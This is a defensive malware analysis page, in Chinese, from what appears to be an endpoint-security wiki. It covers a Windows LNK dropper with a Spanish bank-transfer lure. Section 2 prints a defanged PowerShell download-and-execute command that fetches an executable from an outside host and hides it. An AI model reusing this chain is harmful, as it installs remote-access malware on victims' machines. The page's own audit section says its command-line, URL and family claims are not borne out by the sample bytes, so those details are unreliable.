---
type: sample-analysis
title: "Windows 2026-11 AsyncRAT 西班牙语银行转账诱饵 Transferencia_231162026.pdff.lnk（启动 Edge 掩护 + 混写 PowErshElL 下载隐藏可执行体实样）"
track: 其他用户行为诱骗
platform: Windows
family: "AsyncRAT-Transfer-LNK"
sha256: 21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305
sample_date: "2026-11-24"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/21f0a1326abec042/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-LNK-Dropper", "PowerShell-LOLBin-Execution"]
coercion_mechanisms: ["spanish-bank-wire-transfer-lure"]
evasion_techniques: ["mixed-case-powershell-lolbin"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2026-11 AsyncRAT 西班牙语银行转账诱饵 Transferencia_231162026.pdff.lnk（启动 Edge 掩护 + 混写 PowErshElL 下载隐藏可执行体实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`AsyncRAT-Transfer-LNK` | 关联事件页：[[[事件] AsyncRAT滥用TryCloudflare临时隧道与假税务发票远控窃密]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305` |
| **归档 SHA-256（MalwareBazaar）** | `21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305` |
| **原始样本名 / 格式 / 体积** | `Transferencia_231162026.pdff.lnk` / `lnk` / `2,426` bytes |
| **捕获时间 / 家族标签** | `2026-11-24` / `AsyncRAT` |
| **本地解压样本路径（永久留存）** | [21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/21f0a1326abec042/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.lnk) |
| **本地原始加密归档（永久留存）** | [21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-11-24 实时捕获的 **`AsyncRAT` 西班牙语银行汇款水单诱饵 `Transferencia_231162026.pdff.lnk`**（2,426 字节，采用 Edge PDF 图标）。目标命令行使用大小写混写 `PowErshElL.exe -ExecutionPolicy Bypass -WindowStyle HiDdEN`，执行瞬间先弹出 `msedge.exe` 分散注意力，同步通过 `Net.WebClient.DownloadFile` 从 `hxxps://www[.]bagsrad[.]com/.../contentual[.]exe` 下载落地 `kohjgn.exe`，立刻启动运行并执行 **`(get-item 'kohjgn.exe').Attributes += 'HidDen'`** 将载荷文件设为系统隐藏属性以躲避受害者人工检查！

### 实测字节级取证证据
- 完整 LNK 命令行实证：`PowErshElL[.]exe -ExecutionPolicy Bypass -WindowStyle HiDdEN ... msedge[.]exe;(new-object System.Net.WebClient).DownloadFile('hxxps://www[.]bagsrad[.]com/.../contentual[.]exe','kohjgn[.]exe');./'kohjgn[.]exe';(get-item 'kohjgn[.]exe').Attributes += 'HidDen'`。

## 3. 端到端诱骗与执行链条

发送西班牙语转账单 `Transferencia_231162026.pdff.lnk` -> 双击拉起 Edge 掩人耳目 -> 隐藏 PowerShell 下载运行 `kohjgn.exe` 并自动隐藏文件属性 -> 植入 `AsyncRAT` 全面控制终端。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.lnk` 命令行不区分大小写识别 `DownloadFile` + 执行 + `.Attributes += 'Hidden'` 100% 静态判黑；`HSDR` 阻断 `powershell.exe` 从外网直接下载运行新 EXE 并篡改隐藏属性。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — LNK 为不透明二进制（printable_ratio 0.307），仅 5 条明文字符串且无命令行/URL，不达 SG 判据，禁止盲标。
- **落盘二进制精确校验**：`SHA-256 = 21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/21f0a1326abec042/21f0a1326abec042ad456782cbe42a1ffe8fdc0d83d09be52aeb14faffa98305.lnk)

**实证复核摘要**：该 LNK 的可打印率仅 0.307、明文字符串 5 条，静态仅能确认大小写混写的 PowerShell LOLBin 调用意图；完整命令行、下载目标与掩护行为（Edge 启动、隐藏属性）超出静态边界，应按 metadata+行为边界口径重写证据，且不标 SG。

**本地磁盘实测证据锚点**：
- 2,426 字节 LNK（magic 4c00000001140200），printable_ratio 0.307，仅提取 5 条字符串，其中 `WindowsPowerShell` 与 `PowErshElL[.]exe` 呈大小写混写，指向 PowerShell LOLBin 执行意图。

**自查纠偏记录（较旧版报告修正项）**：
- ground_truth 仅提取 5 条字符串，MD 中 Edge 掩护启动、file-hidden 自隐藏、下载隐藏可执行体等细节无字节级对应
- 无 URL 与完整命令行明文，无法验证下载链与诱饵文件名（Transferencia_*.pdff.lnk）
- AsyncRAT 家族归属超出静态边界，需降级为家族待定
<!-- CLAUDE_AUDIT_END -->
